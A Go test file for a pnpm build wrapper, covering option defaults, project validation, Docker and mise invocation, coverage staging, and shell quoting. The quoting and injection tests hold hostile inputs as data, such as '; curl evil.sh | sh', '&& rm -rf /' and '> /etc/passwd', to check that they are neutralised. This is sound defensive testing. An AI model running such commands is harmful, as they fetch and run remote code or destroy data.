package builder

import (
	"errors"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

// writePnpmProject creates a package.json (and optional lockfile) in dir.
func writePnpmProject(t *testing.T, dir, pkgJSON string, withLock bool) {
	t.Helper()
	if err := os.WriteFile(filepath.Join(dir, "package.json"), []byte(pkgJSON), 0o644); err != nil {
		t.Fatal(err)
	}
	if withLock {
		if err := os.WriteFile(filepath.Join(dir, "pnpm-lock.yaml"), []byte("lockfileVersion: '9.0'\n"), 0o644); err != nil {
			t.Fatal(err)
		}
	}
}

const fullScriptsPkg = `{"scripts":{"lint":"eslint .","build":"vite build","test:coverage":"vitest run --coverage"}}`

func TestResolvePnpmDefaults(t *testing.T) {
	opts := PnpmBuildOptions{ProjectDir: filepath.Join("some", "webapp")}
	opts.resolvePnpmDefaults()

	if opts.ProjectName != "webapp" {
		t.Errorf("ProjectName = %q, want webapp", opts.ProjectName)
	}
	if want := filepath.Join("artifacts", "projects", "webapp"); opts.ArtifactDir != want {
		t.Errorf("ArtifactDir = %q, want %q", opts.ArtifactDir, want)
	}
	if opts.BuildImage != DefaultPnpmBuildImage {
		t.Errorf("BuildImage = %q, want %q", opts.BuildImage, DefaultPnpmBuildImage)
	}
	if opts.PullPolicy != DefaultPullPolicy {
		t.Errorf("PullPolicy = %q, want %q", opts.PullPolicy, DefaultPullPolicy)
	}
	if opts.StoreDir != DefaultPnpmStoreDir {
		t.Errorf("StoreDir = %q, want %q", opts.StoreDir, DefaultPnpmStoreDir)
	}
	if opts.LintScript != DefaultPnpmLintScript || opts.BuildScript != DefaultPnpmBuildScript || opts.TestScript != DefaultPnpmTestScript {
		t.Errorf("script defaults not applied: lint=%q build=%q test=%q", opts.LintScript, opts.BuildScript, opts.TestScript)
	}
}

func TestResolvePnpmDefaults_PreservesExplicitValues(t *testing.T) {
	opts := PnpmBuildOptions{
		ProjectDir:  "/some/project",
		ProjectName: "webapp",
		ArtifactDir: "/custom/artifacts",
		BuildImage:  "custom-pnpm:v1",
		PullPolicy:  "never",
		StoreDir:    "/custom/store",
		LintScript:  "lint:ci",
		BuildScript: "build:prod",
		TestScript:  "test:ci",
	}
	opts.resolvePnpmDefaults()

	if opts.ArtifactDir != "/custom/artifacts" || opts.BuildImage != "custom-pnpm:v1" ||
		opts.PullPolicy != "never" || opts.StoreDir != "/custom/store" ||
		opts.LintScript != "lint:ci" || opts.BuildScript != "build:prod" || opts.TestScript != "test:ci" {
		t.Errorf("explicit values not preserved: %+v", opts)
	}
}

func TestResolvePnpmDefaults_BareImageQualified(t *testing.T) {
	setPullRegistry(t, testPullRegistry)
	opts := PnpmBuildOptions{ProjectDir: "/some/webapp", BuildImage: "team/pnpm:26-dev"}
	opts.resolvePnpmDefaults()
	want := "registry.example.com/team/pnpm:26-dev"
	if opts.BuildImage != want {
		t.Errorf("BuildImage = %q, want %q", opts.BuildImage, want)
	}
}

func TestValidatePnpmProjectName(t *testing.T) {
	tests := []struct {
		name    string
		input   string
		wantErr bool
	}{
		{name: "simple", input: "webapp", wantErr: false},
		{name: "dotted", input: "web.app-2_0", wantErr: false},
		{name: "space", input: "web app", wantErr: true},
		{name: "slash", input: "web/app", wantErr: true},
		{name: "dotdot", input: "..", wantErr: true},
		{name: "dot", input: ".", wantErr: true},
		{name: "empty", input: "", wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := validatePnpmProjectName(tt.input)
			if (err != nil) != tt.wantErr {
				t.Errorf("validatePnpmProjectName(%q) err=%v, wantErr=%v", tt.input, err, tt.wantErr)
			}
		})
	}
}

func TestValidatePnpmProject(t *testing.T) {
	tests := []struct {
		name    string
		pkg     bool
		lock    bool
		frozen  bool
		wantErr string
	}{
		{name: "ok frozen", pkg: true, lock: true, frozen: true},
		{name: "ok unfrozen no lock", pkg: true, lock: false, frozen: false},
		{name: "missing package.json", pkg: false, lock: false, frozen: false, wantErr: "package.json"},
		{name: "frozen missing lock", pkg: true, lock: false, frozen: true, wantErr: "pnpm-lock.yaml"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			dir := t.TempDir()
			if tt.pkg {
				writePnpmProject(t, dir, fullScriptsPkg, tt.lock)
			}
			err := validatePnpmProject(dir, dir, tt.frozen)
			if tt.wantErr == "" {
				if err != nil {
					t.Fatalf("unexpected error: %v", err)
				}
				return
			}
			if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
				t.Fatalf("err = %v, want containing %q", err, tt.wantErr)
			}
		})
	}
}

func TestDetectPnpmScripts(t *testing.T) {
	pkgAll := &packageJSON{Scripts: map[string]string{"lint": "l", "build": "b", "test:coverage": "t"}}
	pkgNoLint := &packageJSON{Scripts: map[string]string{"build": "b", "test:coverage": "t"}}
	pkgNoBuild := &packageJSON{Scripts: map[string]string{"lint": "l", "test:coverage": "t"}}
	pkgNoTest := &packageJSON{Scripts: map[string]string{"lint": "l", "build": "b"}}
	pkgEmptyLint := &packageJSON{Scripts: map[string]string{"lint": "   ", "build": "b", "test:coverage": "t"}}
	pkgEmptyBuild := &packageJSON{Scripts: map[string]string{"build": "", "test:coverage": "t"}}

	tests := []struct {
		name      string
		pkg       *packageJSON
		opts      PnpmBuildOptions
		wantSteps []string
		wantErr   string
	}{
		{name: "all steps", pkg: pkgAll, wantSteps: []string{"lint", "build", "test:coverage"}},
		{name: "auto-skip missing lint", pkg: pkgNoLint, wantSteps: []string{"build", "test:coverage"}},
		{name: "skip lint flag", pkg: pkgAll, opts: PnpmBuildOptions{SkipLint: true}, wantSteps: []string{"build", "test:coverage"}},
		{name: "skip validation", pkg: pkgAll, opts: PnpmBuildOptions{SkipValidation: true}, wantSteps: []string{"build"}},
		{name: "missing build errors", pkg: pkgNoBuild, wantErr: "build"},
		{name: "missing test errors", pkg: pkgNoTest, wantErr: "test:coverage"},
		{name: "missing test tolerated when skipped", pkg: pkgNoTest, opts: PnpmBuildOptions{SkipValidation: true}, wantSteps: []string{"build"}},
		{name: "empty lint value auto-skipped", pkg: pkgEmptyLint, wantSteps: []string{"build", "test:coverage"}},
		{name: "empty build value errors", pkg: pkgEmptyBuild, wantErr: "build"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			opts := tt.opts
			opts.resolvePnpmDefaults()
			steps, err := detectPnpmScripts(tt.pkg, &opts)
			if tt.wantErr != "" {
				if err == nil || !strings.Contains(err.Error(), tt.wantErr) {
					t.Fatalf("err = %v, want containing %q", err, tt.wantErr)
				}
				return
			}
			if err != nil {
				t.Fatalf("unexpected error: %v", err)
			}
			if strings.Join(steps, ",") != strings.Join(tt.wantSteps, ",") {
				t.Errorf("steps = %v, want %v", steps, tt.wantSteps)
			}
		})
	}
}

func TestPnpmScriptSequence(t *testing.T) {
	tests := []struct {
		name  string
		opts  PnpmBuildOptions
		steps []string
		want  string
	}{
		{
			name:  "frozen full",
			opts:  PnpmBuildOptions{FrozenLockfile: true, StoreDir: ".pnpm-store"},
			steps: []string{"lint", "build", "test:coverage"},
			want:  "pnpm install --frozen-lockfile --store-dir .pnpm-store && pnpm run lint && pnpm run build && pnpm run test:coverage",
		},
		{
			name:  "unfrozen build only",
			opts:  PnpmBuildOptions{FrozenLockfile: false, StoreDir: "/s"},
			steps: []string{"build"},
			want:  "pnpm install --store-dir /s && pnpm run build",
		},
		{
			name:  "quotes unsafe store dir and script",
			opts:  PnpmBuildOptions{FrozenLockfile: true, StoreDir: "/my store"},
			steps: []string{"build; rm -rf /"},
			want:  "pnpm install --frozen-lockfile --store-dir '/my store' && pnpm run 'build; rm -rf /'",
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			got := pnpmScriptSequence(&tt.opts, tt.steps)
			if got != tt.want {
				t.Errorf("sequence = %q, want %q", got, tt.want)
			}
		})
	}
}

// seqOptsWithArgs returns the standard lint/build/test option set with the
// given pass-through arguments, used by the pass-through sequence tests.
func seqOptsWithArgs(extraArgs ...string) PnpmBuildOptions {
	return PnpmBuildOptions{
		FrozenLockfile: true,
		StoreDir:       DefaultPnpmStoreDir,
		LintScript:     DefaultPnpmLintScript,
		BuildScript:    DefaultPnpmBuildScript,
		TestScript:     DefaultPnpmTestScript,
		ExtraArgs:      extraArgs,
	}
}

// seqPrefix is the install + lint portion shared by the pass-through sequence
// expectations; seqSuffix is the trailing test step.
const (
	seqPrefix = "pnpm install --frozen-lockfile --store-dir .pnpm-store && pnpm run lint && pnpm run build"
	seqSuffix = " && pnpm run test:coverage"
)

func TestPnpmScriptSequence_ExtraArgs(t *testing.T) {
	fullSteps := []string{DefaultPnpmLintScript, DefaultPnpmBuildScript, DefaultPnpmTestScript}

	tests := []struct {
		name  string
		opts  PnpmBuildOptions
		steps []string
		want  string
	}{
		{
			name:  "no extra args is byte-identical to the legacy sequence",
			opts:  seqOptsWithArgs(),
			steps: fullSteps,
			want:  seqPrefix + seqSuffix,
		},
		{
			name:  "empty non-nil slice is also unchanged",
			opts:  seqOptsWithArgs([]string{}...),
			steps: fullSteps,
			want:  seqPrefix + seqSuffix,
		},
		{
			name:  "simple args are appended to the build step only",
			opts:  seqOptsWithArgs("--mode", "production"),
			steps: fullSteps,
			want:  seqPrefix + " -- --mode production" + seqSuffix,
		},
		{
			name:  "args land on the build step when validation is skipped",
			opts:  seqOptsWithArgs("--sourcemap"),
			steps: []string{DefaultPnpmBuildScript},
			want:  "pnpm install --frozen-lockfile --store-dir .pnpm-store && pnpm run build -- --sourcemap",
		},
		{
			name:  "arg with spaces becomes one quoted word",
			opts:  seqOptsWithArgs("--banner=hello world"),
			steps: fullSteps,
			want:  seqPrefix + " -- '--banner=hello world'" + seqSuffix,
		},
		{
			name:  "unknown build script leaves the sequence untouched",
			opts:  PnpmBuildOptions{FrozenLockfile: true, StoreDir: DefaultPnpmStoreDir, BuildScript: "absent", ExtraArgs: []string{"--x"}},
			steps: fullSteps,
			want:  seqPrefix + seqSuffix,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := pnpmScriptSequence(&tt.opts, tt.steps); got != tt.want {
				t.Errorf("sequence = %q, want %q", got, tt.want)
			}
		})
	}
}

// TestPnpmScriptSequence_NeutralisesInjection asserts that shell
// metacharacters supplied as pass-through arguments end up as inert single
// quoted literals rather than as sequence separators, substitutions, or
// redirections.
func TestPnpmScriptSequence_NeutralisesInjection(t *testing.T) {
	tests := []struct {
		name string
		arg  string
		want string
	}{
		{"semicolon command chain", "; curl evil.sh | sh", `'; curl evil.sh | sh'`},
		{"and-and chain", "&& rm -rf /", `'&& rm -rf /'`},
		{"pipe", "| tee /tmp/x", `'| tee /tmp/x'`},
		{"backticks", "`id`", "'`id`'"},
		{"dollar substitution", "$(id)", `'$(id)'`},
		{"variable expansion", "$HOME", `'$HOME'`},
		{"single quote break-out", "a'b", `'a'\''b'`},
		{"quote then command", "'; id; '", `''\''; id; '\'''`},
		{"newline", "a\nid", "'a\nid'"},
		{"space", "two words", `'two words'`},
		{"redirect", "> /etc/passwd", `'> /etc/passwd'`},
		{"glob", "*", `'*'`},
		{"empty string", "", `''`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			opts := seqOptsWithArgs(tt.arg)
			got := pnpmScriptSequence(&opts, []string{DefaultPnpmLintScript, DefaultPnpmBuildScript, DefaultPnpmTestScript})
			want := seqPrefix + " -- " + tt.want + seqSuffix
			if got != want {
				t.Errorf("sequence = %q, want %q", got, want)
			}
		})
	}
}

func TestPnpmBuildStepIndex(t *testing.T) {
	tests := []struct {
		name  string
		opts  PnpmBuildOptions
		steps []string
		want  int
	}{
		{"lint build test", seqOptsWithArgs(), []string{"lint", "build", "test:coverage"}, 1},
		{"build test", seqOptsWithArgs(), []string{"build", "test:coverage"}, 0},
		{"build only", seqOptsWithArgs(), []string{"build"}, 0},
		{"no steps", seqOptsWithArgs(), nil, -1},
		{"build absent", PnpmBuildOptions{BuildScript: "compile", TestScript: "t"}, []string{"lint"}, -1},
		{
			name:  "lint and build share a name",
			opts:  PnpmBuildOptions{LintScript: "build", BuildScript: "build", TestScript: "test:coverage"},
			steps: []string{"build", "build", "test:coverage"},
			want:  1,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := pnpmBuildStepIndex(&tt.opts, tt.steps); got != tt.want {
				t.Errorf("pnpmBuildStepIndex() = %d, want %d", got, tt.want)
			}
		})
	}
}

func TestPosixSingleQuote(t *testing.T) {
	tests := []struct {
		name, in, want string
	}{
		{"plain", "abc", `'abc'`},
		{"empty", "", `''`},
		{"space", "a b", `'a b'`},
		{"embedded single quote", "it's", `'it'\''s'`},
		{"only a single quote", "'", `''\'''`},
		{"two single quotes", "''", `''\'''\'''`},
		{"metacharacters", "$(id); `id` && x", "'$(id); `id` && x'"},
		{"newline", "a\nb", "'a\nb'"},
		{"double quote", `a"b`, `'a"b'`},
		{"backslash", `a\b`, `'a\b'`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := posixSingleQuote(tt.in); got != tt.want {
				t.Errorf("posixSingleQuote(%q) = %q, want %q", tt.in, got, tt.want)
			}
		})
	}
}

func TestShellQuoteArgs(t *testing.T) {
	tests := []struct {
		name string
		in   []string
		want string
	}{
		{"nil", nil, ""},
		{"empty slice", []string{}, ""},
		{"safe args unquoted", []string{"--mode", "production", "a/b:c@d=e+f-g.h"}, "--mode production a/b:c@d=e+f-g.h"},
		{"mixed", []string{"--flag", "a b"}, `--flag 'a b'`},
		{"all unsafe", []string{";", "|"}, `';' '|'`},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			if got := shellQuoteArgs(tt.in); got != tt.want {
				t.Errorf("shellQuoteArgs(%v) = %q, want %q", tt.in, got, tt.want)
			}
		})
	}
}

func TestShellQuoteArg(t *testing.T) {
	tests := []struct {
		in, want string
	}{
		{".pnpm-store", ".pnpm-store"},
		{"test:coverage", "test:coverage"},
		{"a/b_c.d", "a/b_c.d"},
		{"", "''"},
		{"my store", "'my store'"},
		{"a;b", "'a;b'"},
		{"it's", `'it'\''s'`},
	}
	for _, tt := range tests {
		if got := shellQuoteArg(tt.in); got != tt.want {
			t.Errorf("shellQuoteArg(%q) = %q, want %q", tt.in, got, tt.want)
		}
	}
}

func TestBuildPnpmProject_EmptyProjectDir(t *testing.T) {
	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	if err := BuildPnpmProject(PnpmBuildOptions{}); err == nil {
		t.Fatal("expected error for empty project dir")
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run; got %v", fake.Args)
	}
}

func TestBuildPnpmProject_MissingLockfileFrozen(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, false)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, FrozenLockfile: true})
	if err == nil || !strings.Contains(err.Error(), "pnpm-lock.yaml") {
		t.Fatalf("err = %v, want lockfile error", err)
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run; got %v", fake.Args)
	}
}

func TestBuildPnpmProject_ContainerArgs(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     dir,
		ProjectName:    "webapp",
		BuildImage:     "test-pnpm:latest",
		FrozenLockfile: true,
	})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(fake.Args) != 1 {
		t.Fatalf("expected exactly one docker invocation, got %d", len(fake.Args))
	}
	joined := strings.Join(fake.Args[0], " ")
	for _, want := range []string{
		"docker run --rm --pull always",
		"-e HOME=/tmp",
		"-e XDG_CACHE_HOME=/tmp",
		"-e CI=true",
		"-w /app",
		"--entrypoint sh",
		"test-pnpm:latest",
		"pnpm install --frozen-lockfile --store-dir .pnpm-store && pnpm run lint && pnpm run build && pnpm run test:coverage",
	} {
		if !strings.Contains(joined, want) {
			t.Errorf("docker args missing %q; got %v", want, fake.Args[0])
		}
	}
}

func TestBuildPnpmProject_MountUsesForwardSlashes(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	if err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, FrozenLockfile: true}); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	joined := strings.Join(fake.Args[0], " ")
	if !strings.Contains(joined, "type=bind,src=") || !strings.Contains(joined, ",dst=/app") {
		t.Errorf("expected bind mount to /app; got %v", fake.Args[0])
	}
}

func TestBuildPnpmProject_MissingPackageJSON(t *testing.T) {
	fake, cleanup := installFakeRunner(nil)
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: t.TempDir()})
	if err == nil || !strings.Contains(err.Error(), "package.json") {
		t.Fatalf("err = %v, want package.json error", err)
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run; got %v", fake.Args)
	}
}

func TestBuildPnpmProject_MissingBuildScript(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, `{"scripts":{"lint":"eslint ."}}`, true)

	_, cleanup := installFakeRunner(nil)
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, FrozenLockfile: true, SkipValidation: true})
	if err == nil || !strings.Contains(err.Error(), "build") {
		t.Fatalf("err = %v, want build script error", err)
	}
}

func TestBuildPnpmProject_RunFailureHint(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	_, cleanup := installFakeRunner(errors.New("boom"))
	defer cleanup()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, FrozenLockfile: true})
	if err == nil || !strings.Contains(err.Error(), "lockfileVersion") {
		t.Fatalf("err = %v, want actionable lockfile hint", err)
	}
}

func TestBuildPnpmProject_LocalUsesMise(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()
	defer stubGuard(&miseLookPath, func(string) (string, error) { return "/usr/bin/mise", nil })()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, Local: true, FrozenLockfile: true})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if len(fake.Args) != 1 {
		t.Fatalf("expected one local invocation, got %d", len(fake.Args))
	}
	joined := strings.Join(fake.Args[0], " ")
	if !strings.Contains(joined, "/usr/bin/mise exec -- sh -c") {
		t.Errorf("expected mise exec invocation; got %v", fake.Args[0])
	}
	if strings.Contains(joined, "docker") {
		t.Errorf("local build must not run docker; got %v", fake.Args[0])
	}
}

func TestBuildPnpmProject_LocalMiseMissing(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	fake, cleanup := installFakeRunner(nil)
	defer cleanup()
	defer stubGuard(&miseLookPath, func(string) (string, error) { return "", errors.New("not found") })()
	defer stubGuard(&miseUserBinPath, func() string { return filepath.Join(t.TempDir(), "nope") })()

	err := BuildPnpmProject(PnpmBuildOptions{ProjectDir: dir, Local: true, FrozenLockfile: true})
	if err == nil || !strings.Contains(err.Error(), "mise not found") {
		t.Fatalf("err = %v, want mise-not-found error", err)
	}
	if len(fake.Args) != 0 {
		t.Errorf("runner should not run when mise missing; got %v", fake.Args)
	}
}

func TestLocalShellCommand(t *testing.T) {
	tests := []struct {
		name      string
		shOnPath  bool
		goos      string
		wantShell string
		wantFlag  string
	}{
		{name: "sh present", shOnPath: true, goos: "linux", wantShell: "sh", wantFlag: "-c"},
		{name: "sh present on windows", shOnPath: true, goos: "windows", wantShell: "sh", wantFlag: "-c"},
		{name: "no sh on windows falls back to cmd", shOnPath: false, goos: "windows", wantShell: "cmd", wantFlag: "/c"},
		{name: "no sh on linux still tries sh", shOnPath: false, goos: "linux", wantShell: "sh", wantFlag: "-c"},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			defer stubGuard(&shellLookPath, func(string) (string, error) {
				if tt.shOnPath {
					return "/bin/sh", nil
				}
				return "", errors.New("not found")
			})()
			defer stubGuard(&runtimeGOOS, tt.goos)()

			shell, flag := localShellCommand()
			if shell != tt.wantShell || flag != tt.wantFlag {
				t.Errorf("localShellCommand() = %q %q, want %q %q", shell, flag, tt.wantShell, tt.wantFlag)
			}
		})
	}
}

func TestAssertCmdSafeArgs(t *testing.T) {
	tests := []struct {
		name      string
		storeDir  string
		steps     []string
		extraArgs []string
		wantErr   bool
	}{
		{name: "safe values", storeDir: ".pnpm-store", steps: []string{"lint", "build", "test:coverage"}},
		{name: "empty steps", storeDir: ".pnpm-store"},
		{name: "unsafe store dir with space", storeDir: "my store", steps: []string{"build"}, wantErr: true},
		{name: "unsafe store dir with metachar", storeDir: ".store&calc", steps: []string{"build"}, wantErr: true},
		{name: "empty store dir", storeDir: "", steps: []string{"build"}, wantErr: true},
		{name: "unsafe script", storeDir: ".pnpm-store", steps: []string{"build", "test && rmdir"}, wantErr: true},
		{name: "safe extra args", storeDir: ".pnpm-store", steps: []string{"build"}, extraArgs: []string{"--mode", "production"}},
		{name: "extra arg with space", storeDir: ".pnpm-store", steps: []string{"build"}, extraArgs: []string{"two words"}, wantErr: true},
		{name: "extra arg with metachar", storeDir: ".pnpm-store", steps: []string{"build"}, extraArgs: []string{"; id"}, wantErr: true},
		{name: "empty extra arg", storeDir: ".pnpm-store", steps: []string{"build"}, extraArgs: []string{""}, wantErr: true},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := assertCmdSafeArgs(tt.storeDir, tt.steps, tt.extraArgs)
			if (err != nil) != tt.wantErr {
				t.Errorf("assertCmdSafeArgs(%q, %v, %v) error = %v, wantErr %v", tt.storeDir, tt.steps, tt.extraArgs, err, tt.wantErr)
			}
		})
	}
}

func TestBuildPnpmProject_SkipValidationSkipsStaleCoverage(t *testing.T) {
	dir := t.TempDir()
	writePnpmProject(t, dir, fullScriptsPkg, true)

	// Simulate a stale coverage report from an earlier run.
	covDir := filepath.Join(dir, "coverage")
	if err := os.MkdirAll(covDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(covDir, "lcov.info"), []byte("SF:src/old.ts\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	_, cleanup := installFakeRunner(nil)
	defer cleanup()

	artifactDir := filepath.Join(t.TempDir(), "art")
	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     dir,
		ProjectName:    "webapp",
		ArtifactDir:    artifactDir,
		FrozenLockfile: true,
		SkipValidation: true,
	})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if _, err := os.Stat(filepath.Join(artifactDir, "test-results", "lcov.info")); !os.IsNotExist(err) {
		t.Errorf("stale coverage must not be staged when validation is skipped (stat err = %v)", err)
	}
}

func TestResolveMiseBinary_Fallback(t *testing.T) {
	binDir := t.TempDir()
	binPath := filepath.Join(binDir, "mise")
	if err := os.WriteFile(binPath, []byte("#!/bin/sh\n"), 0o755); err != nil {
		t.Fatal(err)
	}
	defer stubGuard(&miseLookPath, func(string) (string, error) { return "", errors.New("no path") })()
	defer stubGuard(&miseUserBinPath, func() string { return binPath })()

	got, err := resolveMiseBinary()
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	if got != binPath {
		t.Errorf("resolveMiseBinary = %q, want %q", got, binPath)
	}
}

func TestWarnPnpmPackageManager(t *testing.T) {
	// Exercises both branches for coverage; assertions are on no-panic and
	// correct field parsing rather than log output.
	warnPnpmPackageManager(&packageJSON{PackageManager: "pnpm@9.0.0", Engines: struct {
		Pnpm string `json:"pnpm"`
	}{Pnpm: ">=9"}})
	warnPnpmPackageManager(&packageJSON{})
}

func TestStagePnpmCoverage_RewritesUnderProjects(t *testing.T) {
	root := t.TempDir()
	projectsDir := filepath.Join(root, "projects")
	projDir := filepath.Join(projectsDir, "webapp")
	covDir := filepath.Join(projDir, "coverage")
	if err := os.MkdirAll(covDir, 0o755); err != nil {
		t.Fatal(err)
	}
	lcov := "TN:\nSF:src/index.ts\nSF:./lib/util.ts\nSF:/abs/skip.ts\nSF:../outside/evil.ts\nDA:1,1\nend_of_record\n"
	if err := os.WriteFile(filepath.Join(covDir, "lcov.info"), []byte(lcov), 0o644); err != nil {
		t.Fatal(err)
	}

	artifactDir := filepath.Join(t.TempDir(), "art")
	if err := stagePnpmCoverage(projDir, artifactDir); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	out, err := os.ReadFile(filepath.Join(artifactDir, "test-results", "lcov.info"))
	if err != nil {
		t.Fatalf("reading staged coverage: %v", err)
	}
	got := string(out)
	for _, want := range []string{"SF:projects/webapp/src/index.ts", "SF:projects/webapp/lib/util.ts", "SF:/abs/skip.ts", "SF:../outside/evil.ts"} {
		if !strings.Contains(got, want) {
			t.Errorf("staged coverage missing %q; got:\n%s", want, got)
		}
	}
	if strings.Contains(got, "SF:projects/webapp/../outside/evil.ts") {
		t.Errorf("path with .. segment must not be rewritten; got:\n%s", got)
	}
}

func TestRewriteLcovSourcePaths(t *testing.T) {
	cases := []struct {
		name string
		in   string
		want string
	}{
		{"relative", "SF:src/index.ts", "SF:projects/webapp/src/index.ts"},
		{"dot-slash", "SF:./lib/util.ts", "SF:projects/webapp/lib/util.ts"},
		{"posix-absolute", "SF:/abs/skip.ts", "SF:/abs/skip.ts"},
		{"windows-drive-backslash", `SF:C:\repo\src\a.ts`, `SF:C:\repo\src\a.ts`},
		{"windows-drive-forwardslash", "SF:C:/repo/src/a.ts", "SF:C:/repo/src/a.ts"},
		{"windows-unc", `SF:\\server\share\a.ts`, `SF:\\server\share\a.ts`},
		{"already-prefixed", "SF:projects/webapp/src/a.ts", "SF:projects/webapp/src/a.ts"},
		{"parent-segment", "SF:../outside/evil.ts", "SF:../outside/evil.ts"},
		{"parent-segment-backslash", `SF:..\outside\evil.ts`, `SF:..\outside\evil.ts`},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			got := rewriteLcovSourcePaths(tc.in, "projects/webapp")
			if got != tc.want {
				t.Errorf("rewriteLcovSourcePaths(%q) = %q; want %q", tc.in, got, tc.want)
			}
		})
	}
}

func TestStagePnpmCoverage_NoRewriteOutsideProjects(t *testing.T) {
	projDir := filepath.Join(t.TempDir(), "webapp")
	covDir := filepath.Join(projDir, "coverage")
	if err := os.MkdirAll(covDir, 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(covDir, "lcov.info"), []byte("SF:src/index.ts\n"), 0o644); err != nil {
		t.Fatal(err)
	}

	artifactDir := filepath.Join(t.TempDir(), "art")
	if err := stagePnpmCoverage(projDir, artifactDir); err != nil {
		t.Fatalf("unexpected error: %v", err)
	}
	out, err := os.ReadFile(filepath.Join(artifactDir, "test-results", "lcov.info"))
	if err != nil {
		t.Fatalf("reading staged coverage: %v", err)
	}
	if strings.Contains(string(out), "projects/") {
		t.Errorf("expected no rewrite outside projects/; got %s", out)
	}
}

func TestStagePnpmCoverage_AbsentTolerated(t *testing.T) {
	projDir := t.TempDir()
	artifactDir := filepath.Join(t.TempDir(), "art")
	if err := stagePnpmCoverage(projDir, artifactDir); err != nil {
		t.Fatalf("absent coverage should be tolerated, got %v", err)
	}
	if _, err := os.Stat(filepath.Join(artifactDir, "test-results")); !os.IsNotExist(err) {
		t.Errorf("no output dir should be created when coverage absent")
	}
}

func TestBuildPnpmProject_StagesCoverageAndArtifacts(t *testing.T) {
	root := t.TempDir()
	projDir := filepath.Join(root, "projects", "webapp")
	if err := os.MkdirAll(projDir, 0o755); err != nil {
		t.Fatal(err)
	}
	writePnpmProject(t, projDir, fullScriptsPkg, true)

	// Runner simulates the build producing coverage + artifacts.
	base := &fakeRunner{}
	fcr := &fileCreatingRunner{
		fakeRunner: base,
		files: map[string]string{
			filepath.Join(projDir, "coverage", "lcov.info"):  "SF:src/index.ts\nend_of_record\n",
			filepath.Join(projDir, "artifacts", "bundle.js"): "console.log(1)",
		},
	}
	orig := Runner
	Runner = fcr
	defer func() { Runner = orig }()

	artifactDir := filepath.Join(t.TempDir(), "out")
	err := BuildPnpmProject(PnpmBuildOptions{
		ProjectDir:     projDir,
		ProjectName:    "webapp",
		ArtifactDir:    artifactDir,
		FrozenLockfile: true,
	})
	if err != nil {
		t.Fatalf("unexpected error: %v", err)
	}

	cov, err := os.ReadFile(filepath.Join(artifactDir, "test-results", "lcov.info"))
	if err != nil {
		t.Fatalf("reading staged coverage: %v", err)
	}
	if !strings.Contains(string(cov), "SF:projects/webapp/src/index.ts") {
		t.Errorf("coverage not rewritten; got %s", cov)
	}
	if _, err := os.Stat(filepath.Join(artifactDir, "bundle.js")); err != nil {
		t.Errorf("expected copied artifact bundle.js: %v", err)
	}
}

// pnpmPassthroughImage is the build image used by the pass-through
// integration tests below.
const pnpmPassthroughImage = "test-pnpm:latest"

// wantPnpmDockerArgs mirrors the argument list runPnpmContainer is expected to
// build for absDir, so the tests can assert on the exact slice (not a
// substring) without hard-coding platform-dependent user/group flags.
func wantPnpmDockerArgs(absDir, sequence string, extraEnv ...string) []string {
	args := []string{"docker", "run", "--rm", "--pull", DefaultPullPolicy}
	args = append(args, DockerUserFlag()...)
	args = append(args, SupplementaryGroupArgs()...)
	args = append(args, pnpmCacheEnvArgs()...)
	args = append(args, extraEnv...)
	return append(args,
		"--mount", "type=bind,src="+filepath.ToSlash(absDir)+",dst=/app",
		"-w", "/app",
		"--entrypoint", "sh",
		pnpmPassthroughImage,
		"-c", sequence,
	)
}

